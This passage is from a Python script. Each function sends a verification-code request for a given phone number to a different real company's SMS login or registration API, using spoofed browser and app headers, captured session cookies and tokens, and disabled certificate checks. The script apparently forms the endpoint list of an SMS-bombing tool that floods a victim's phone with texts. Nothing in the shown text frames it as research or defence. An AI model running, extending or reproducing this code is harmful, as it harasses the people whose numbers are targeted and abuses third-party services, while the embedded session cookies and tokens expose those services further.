    headers = {'Content-Type': 'application/json; charset=UTF-8', 'Host': 'admin.lanchengservice.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.6', 'trackId': '34b87ce1-95e3-4950-9baf-a31be4aae7f2', 'fromApp': 'app', 'sign': '35958c96c62e292f13e98447c663b6b5f0941ee7a678c9f3fc316f6b9a739a8f', 'regionId': '-1', 'lat': '', 'lng': '', 'sessionId': '', 'version': '146', 'timestamp': '1790039185', 'loginDevice': 'iPA2375'}
    payload = {'messageType': '1', 'smsTypeEnum': 'SMS_TYPE_1', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_192_tongguiapi_jyp(phone):
    url = 'https://tongguiapi.jyp.com/api/v1/send-sms'
    headers = {'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJleHAiOjE3OTI2MzUyNDYsImlhdCI6MTc5MDA0MzI0NiwicGhvbmUiOiJndWVzdCIsInVzZXJfaWQiOjM2NjJ9.09U7upJ-9G9j5vTwJfvTpjPzPRdiMqg3Xm6wCNUM3Rk', 'X-Requested-With': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'tongguiapi.jyp.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'app_type': 'tonggui', 'channel': 'vivo', 'timestrap': '1790043260', 'platform': 'android', 'version': 'v1.0.0', 'device': 'tonggui1a0c6e44fc83539376534', 'sign': 'fef6079dc9e3210bb9579c1a9199bcd1'}
    data = {'mobile': phone}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_193_api_app_jixiangedus(phone):
    url = 'https://api-app.jixiangedus.com/userApi/app/user/sendVerificationCode'
    headers = {'appInfo': 'appName=%E6%AD%A3%E5%90%88%E7%9F%A5%E8%A1%8C&bundleId=com.zz.zhenghezx&versionName=1.0.0&versionCode=1&osType=Android&uid=11438&device=iPA2375&osVersion=14', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api-app.jixiangedus.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/4.11.0'}
    payload = {'mobile': phone, 'nationCode': '86', 'type': 1}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_194_api_applet_zhiliaobiaoxun(phone):
    url = 'https://api-applet.zhiliaobiaoxun.com/index/getSmsCode'
    headers = {'Auth-Token': '', 'platform': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8', 'Host': 'api-applet.zhiliaobiaoxun.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'phone': phone, 'type': '1'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_195_tuini_api_ex_kuaizi(phone):
    url = 'https://tuini-api-ex.kuaizi.co/koc-biz/koc/v1/auth/sms'
    headers = {'Accept-Encoding': 'br,gzip', 'Platform': 'pub-tuiniapp', 'Kz-Api-Sign': 'bba2f5c38586c7248cfdc4b4ab76f7fcadff6e96393ab86d7aa8c0b43fbabcca', 'App-Id': 'tuny_app', 'Timestamp': '1790045052730', 'Device-Id': '922a32593a3726b8', 'versionName': '1.8.5', 'versionCode': '2026091714', 'model': 'iPA2375', 'SDKVersionName': '14', 'Manufacturer': 'vivo', 'os': 'android', 'Content-Type': 'application/json; charset=utf-8', 'Host': 'tuini-api-ex.kuaizi.co', 'Connection': 'Keep-Alive', 'User-Agent': 'okhttp/4.12.0'}
    payload = {'phone': phone, 'portal': 'koc', 'client_type': 2}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_196_nbminstar(phone):
    url = 'http://api.nbminstar.cn/app/auth/code/send'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'api.nbminstar.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_197_hanvon(phone):
    url = 'https://api.hanvon.com/aishoot/api/user/getverifycode'
    headers = {'Content-Type': 'application/json', 'Host': 'api.hanvon.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.1'}
    payload = {'userName': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_198_mxstc(phone):
    url = 'https://www.mxstc.com/numerology-gateway/numerology/oauth/sms/code'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'www.mxstc.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'sl-session=d0JJVMBalWqctFhn/ieJmw=='}
    payload = {'type': 1, 'phoneNumber': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_199_lz_lcnye(phone):
    url = 'http://lz.lcnye.com/carSale/system/sms/send/json'
    headers = {'Content-Type': 'application/json', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'lz.lcnye.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'phone': phone, 'type': '1'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_200_prod_api_shineray_motors(phone):
    url = 'https://prod-api.shineray-motors.com/prod-api/auth/sendCaptchaCode'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app shineraycar.ownerapp (Immersed/28.0) Html5Plus/1.0', 'Host': 'prod-api.shineray-motors.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    params = {'phonenumber': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_201_investingov(phone):
    url = 'https://investingov.com/user/getCode.html'
    headers = {'Host': 'investingov.com', 'sec-ch-ua-platform': '"Windows"', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://investingov.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://investingov.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'Cookie': 'think_lang=zh-tw; PHPSESSID=2d53b3adee4b1bb00cb1f0def84ec1f3; thinkphp_show_page_trace=0|0; Hm_lvt_a11233d083d8bb308e94681fb87df65d=1791258066; Hm_lpvt_a11233d083d8bb308e94681fb87df65d=1791258066; HMACCOUNT=0B6E4680703B818E', 'priority': 'u=1, i'}
    data = {'mobile': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_202_iam_jinbizhihui(phone):
    url = 'https://iam.jinbizhihui.com/esc-sso/api/v3/sms/send'
    headers = {'host': 'iam.jinbizhihui.com', 'language': 'zh-CN', 'sec-ch-ua-platform': '"Windows"', 'accept-language': 'zh-CN', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'browserid': 'wC56opdioXwGeCqPKl2iIoOMtUBTQ2kqOZtsMnR/7FTy70lkdca0v/OmO2snLn9j', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/plain, */*', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://iam.jinbizhihui.com/esc-sso/login/page', 'accept-encoding': 'gzip, deflate, br, zstd', 'cookie': 'ssoBrowserId=6d6f86a185a940dcad42031b0b1dc22c; tgw_l7_route=2aa0891c5e05afa2741897fbde9469ca; pg-rl=7d7857b998e502c9a125b49719cdbc52d048a5806fe3d32896165db67ba980e2fb02b3575bc1c659fd365c8eaf061a34; browserId=wC56opdioXwGeCqPKl2iIoOMtUBTQ2kqOZtsMnR%2F7FTy70lkdca0v%2FOmO2snLn9j', 'priority': 'u=1, i'}
    params = {'username': phone, '_': '1791175052869'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_203_47_97(phone):
    url = 'https://47.97.167.85/auth/get-sms-code'
    headers = {'host': '47.97.167.85', 'sec-ch-ua-platform': '"Windows"', 'x-csrf-token': 'yUtjQq2TVg5YfXy0c1G7QSI9mZz2HdeHtrjzfNLk', 'x-requested-with': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/javascript, */*; q=0.01', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://47.97.167.85/admin/auth/login', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'laravel_test_session=wdi7usQoqWDIT28got8VO0JW2s4P76CcGhGAj570', 'priority': 'u=1, i'}
    params = {'phone': phone}
    try:
        return requests.get(url, params=params, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_204_sso_p_asia(phone):
    url = 'https://sso-p.asia.4px.com/computerLogin/mobile/dynamic'
    headers = {'host': 'sso-p.asia.4px.com', 'sec-ch-ua-platform': '"Windows"', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'x-requested-with': 'XMLHttpRequest', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': 'application/json, text/javascript, */*; q=0.01', 'content-type': 'application/json', 'bx-v': '2.5.37', 'origin': 'https://sso-p.asia.4px.com', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://sso-p.asia.4px.com/login', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'SESSION=aa1ace7f-48c8-4fbd-a2e7-a37d16f1881b; xlly_s=1; loginTypeIndexName=0; tfstk=g0arn848JaQzXEWg_50FgW7Kn4u-82W1LyMItWVnNYDoFYwUuWHfwUZ52ol097m3P4N736y0B7iQ8WLEtW2dwv1Rc7F-J2X1CO__w7QqiHk_80xDofND-LYlcqfkL5flCN__Zeqff-B_AtXVoXhn-bmntqfqOf0ntU2nnmci1L0n-JfqoXhyqpcoqmcm1xDn-023islKnb0n-JVcgXh-A7VHufil7Wa49Mp0T0kgZx8a6rcltA7tEe2zojmz-7Dqcmaqa0kiAK9J2z2btza-DgKSJSZaLk2Gh3MubfyqfuWwzRy-t-c0F6tKgkP3W4nk9eeZzJogrmRH850oeql0S6tthrk7Kzoc1FoIoPiirosAFDgr_J48UB83ISN_ymUFQKDLVf3mTyCMYvoh4dpKiS-UJuJHY0cxgA1VgqlcULLJhytwvHnmWjk1Nbtpv0cxgA1VgHKKmxhqC_G5.; isg=BFlZds4GVwuMswufwI4iawFvaEUz5k2YnQHA-HsOfAD_gnwUwjAqaRrUgE70OuXQ', 'priority': 'u=1, i'}
    params = {'_bx-v': '2.5.37'}
    payload = {'username': phone, 'tenantCode': '4PX'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_205_5aww(phone):
    url = 'https://api.5aww.com/v1/phone/code'
    headers = {'Host': 'api.5aww.com', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/json', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://www.5azj.com', 'Sec-Fetch-Site': 'cross-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://www.5azj.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_206_server_pharnexcloud(phone):
    url = 'https://server.pharnexcloud.com/external/authenticate/verification_codes'
    headers = {'host': 'server.pharnexcloud.com', 'sec-ch-ua-platform': '"Windows"', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'accept': '*/*', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8', 'sec-ch-ua-mobile': '?0', 'origin': 'https://open.bcpmdata.com', 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://open.bcpmdata.com/', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'priority': 'u=1, i'}
    data = {'phone': phone, 'scope': 'safe_verify'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_207_112_124(phone):
    url = 'https://112.124.44.146/api/login/sms-code'
    headers = {'Host': '112.124.44.146', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'Content-Type': 'application/json', 'sec-ch-ua-mobile': '?0', 'Accept': '*/*', 'Origin': 'https://112.124.44.146', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://112.124.44.146/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6'}
    payload = {'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_208_lt95(phone):
    url = 'https://www.lt95.com/xhminiapp/sms/send'
    headers = {'Host': 'api.lt95.com', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; V2231A Build/BP2A.250605.031.A3; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/150.0.7871.181 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/38.0)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'storeid': '91000043', 'platform': 'H5', 'Cookie': 'server_session_9709625b=430417e86e15dde1ecfe55d504e33fe5'}
    payload = {'mobile': phone, 'event': 'changepwd'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_209_panda_home(phone):
    url = 'https://www.panda-home.com/Common/SendMsg'
    headers = {'Host': 'www.panda-home.com', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Windows"', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'EagleEye-TraceID': 'b86a13c817911195395941002b6ad1', 'EagleEye-SessionID': 'k8mzRuzytbUuhL9LUz4yl0hd0610', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'Accept': 'application/json, text/javascript, */*; q=0.01', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'EagleEye-pAppName': 'dvrfrz58uy@7e11b3f103b6ad1', 'Origin': 'https://www.panda-home.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://www.panda-home.com/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'Cookie': 'acw_tc=743e2c3a17911194494832189ea07456942aaf8c8f5b5d31b156d03f7f36c9; ASP.NET_SessionId=od5luhl0buhys5phrsorstwd; __RequestVerificationToken=HGqd18-XPUc4F20rBH_11-KW0EvZ7-adJbTuCLFo7_y1Dx0efE3mn3y09k_ZCRJTmnvaR_YwDF29CsdMdOkefh8pcGKAnsEIsRj_lutyCi81; _ga=GA1.1.524010059.1791119453; Hm_lvt_86ad02a8b3fd7d4512891ae200436725=1791119453; Hm_lpvt_86ad02a8b3fd7d4512891ae200436725=1791119453; HMACCOUNT=0B6E4680703B818E; 53gid2=17361201960002; visitor_type=new; 53gid0=17361201960002; 53gid1=17361201960002; 53revisit=1791119454412; 53kf_72197363_from_host=www.panda-home.com; 53kf_72197363_keyword=https%3A%2F%2Ffofa.info%2F; uuid_53kf_72197363=ab2214dba13790c0b4c12c86294c5ef5; 53kf_72197363_land_page=https%253A%252F%252Fwww.panda-home.com%252F; kf_72197363_land_page_ok=1; 53uvid=1; onliner_zdfq72197363=0; _bl_uid=j5m00uFvtL3u1Ia1y14j233k0Uvk; _gcl_au=1.1.398620665.1791119451.-.-.1791119471.567214091.1791119472.1791119471; _ga_63QRRX0BN4=GS2.1.s1791119453$o1$g1$t1791119523$j60$l0$h0'}
    data = {'mobile': phone, 'type': '1'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_210_xapp_ixingoo(phone):
    url = 'https://xapp.ixingoo.com/xapp/sms/sendCode'
    headers = {'appVersion': '3.4.3', 'osType': '2', 'phTypeName': 'iPA2375', 'phOSVersion': '14', 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'xapp.ixingoo.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.13'}
    data = {'userName': phone, 'version': '1.0.0'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_211_wap_dljngw(phone):
    url = 'https://wap.dljngw.cn/ajaxcs/jsonserver.aspx'
    headers = {'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Host': 'wap.dljngw.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    data = {'action': 'PostCodeMsg', 'token': 'false', 'phone': phone}
    try:
        return requests.post(url, data=data, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_212_tingmate(phone):
    url = 'https://tingmate.net/api/auth/sms/send'
    headers = {'host': 'tingmate.net', 'x-platform': 'web', 'sec-ch-ua-platform': '"Windows"', 'x-device-id': '18b276ce-11a6-4791-a53b-3a68dd85df98', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/json', 'sec-ch-ua-mobile': '?0', 'accept': '*/*', 'origin': 'https://tingmate.net', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://tingmate.net/player.html', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'priority': 'u=1, i'}
    payload = {'phone': phone, 'scene': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_213_douzhihui_co(phone):
    url = 'https://www.douzhihui.co/user/mobile/userInfo/sendSmsCode'
    headers = {'host': 'www.douzhihui.co', 'sec-ch-ua-platform': '"Windows"', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36 Edg/154.0.0.0', 'sec-ch-ua': '"Chromium";v="154", "Microsoft Edge";v="154", "Not A(Brand";v="99"', 'content-type': 'application/json', 'sec-ch-ua-mobile': '?0', 'accept': '*/*', 'origin': 'https://www.douzhihui.co', 'sec-fetch-site': 'same-origin', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://www.douzhihui.co/', 'accept-encoding': 'gzip, deflate, br, zstd', 'accept-language': 'zh-TW,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6', 'cookie': 'Hm_lvt_7cea0946e811c716e407910a5ba72749=1791118559; Hm_lpvt_7cea0946e811c716e407910a5ba72749=1791118559; HMACCOUNT=0B6E4680703B818E; Hm_lvt_d9c8b87d10717013641458b300c552e4=1791118574; Hm_lpvt_d9c8b87d10717013641458b300c552e4=1791118574', 'priority': 'u=1, i'}
    payload = {'userAccount': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_214_maogp(phone):
    url = 'https://app.maogp.com/api/user/login/sendMobileCode'
    headers = {'X-Client-Type': 'app', 'utc': '8', 'buildTime': '2609041602', 'timezone': '', 'locale': 'zh-Hans', 'version': '1.0.8', 'platform': 'android 14', 'Authorization': 'Bearer null', 'Secret': '0gFQZetATyiPfspSCJ6f7A==', 'uid': '', 'datetime': 'Wed Sep 23 2026 15:20:38 GMT+0800 (CST)', 'X-Locale-Code': '', 'device': 'vivo iPA2375', 'timestamp': '1.790148038736E9', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'app.maogp.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'server_session_41c7c720=7a2bca87b80e71bebc2c35daee0eb922'}
    payload = {'mobile': phone, 'email': '', 'verifyToken': '', 'event': 'login'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_215_qljkw(phone):
    url = 'http://app.qljkw.net/logistics/api/public/index.php/sendCode'
    headers = {'loginType': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json', 'Host': 'app.qljkw.net', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_216_client_ohplay(phone):
    url = f'https://client.ohplay.airsmartser.com/user/send/message/code?phone={phone}'
    headers = {'user-agent': 'Dart/3.12 (dart:io)', 'iscache': 'false', 'accept-encoding': 'gzip', 'authorization': '', 'systemversion': '14', 'isdevice': 'false', 'build_flag': 'default', 'devicetype': '1', 'version': '3.3.3', 'host': 'client.ohplay.airsmartser.com', 'dsn': '', 'qt-access-token': ''}
    try:
        return requests.post(url, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_217_lwspay_luowice(phone):
    url = 'https://lwspay.luowice.cn/lws/wechatlogin/mobileSend'
    headers = {'user-agent': 'Dart/3.5 (dart:io)', 'content-type': 'application/json', 'accept-encoding': 'gzip', 'host': 'lwspay.luowice.cn'}
    payload = {'event': 'register', 'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_218_yeshi_me(phone):
    url = 'https://api.yeshi.me/yeshi/v1/sms/sendSmsVerify'
    headers = {'os': '1', 'channel': 'vivo', 'appVersion': '1.3.8', 'Authorization': '', 'deviceId': '4b3b13eb-7eb2-4c09-983c-b217974c6d6b', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.yeshi.me', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/5.1.0'}
    payload = {'bizCode': 'foresightx_login', 'phone': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_219_lt95(phone):
    url = 'https://api.lt95.com/xhminiapp/sms/send'
    headers = {'storeid': '91000043', 'platform': 'H5', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json', 'Host': 'api.lt95.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Cookie': 'server_session_9709625b=298744d515c00cff5bbc680db837765f'}
    payload = {'mobile': phone, 'event': 'register'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_220_rainnest_chcmall(phone):
    url = 'https://api.rainnest.chcmall.cn/base/auth_code/send'
    headers = {'Accept': 'application/json, text/plain, */*', 'platform': 'app', 'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 (Immersed/28.0) Html5Plus/1.0', 'Content-Type': 'application/json;charset=UTF-8', 'Host': 'api.rainnest.chcmall.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'target': phone, 'type': 'login'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_221_unionhtgl_yitaopu(phone):
    url = 'https://unionhtgl.yitaopu.com/prod-api/sms/code'
    headers = {'user-agent': 'Mozilla/5.0 (Linux; Android 14; iPA2375 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/116.0.0.0 Safari/537.36 uni-app Html5Plus/1.0 (Immersed/28.0)', 'Content-Type': 'application/json;charset=utf-8', 'Host': 'unionhtgl.yitaopu.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    payload = {'mobile': phone}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=15, verify=False)
    except:
        pass

def ep_222_hz_baoqi56(phone):
    url = 'https://hz.baoqi56.com/oas-v1/pub-api-config/captcha/send/registration'
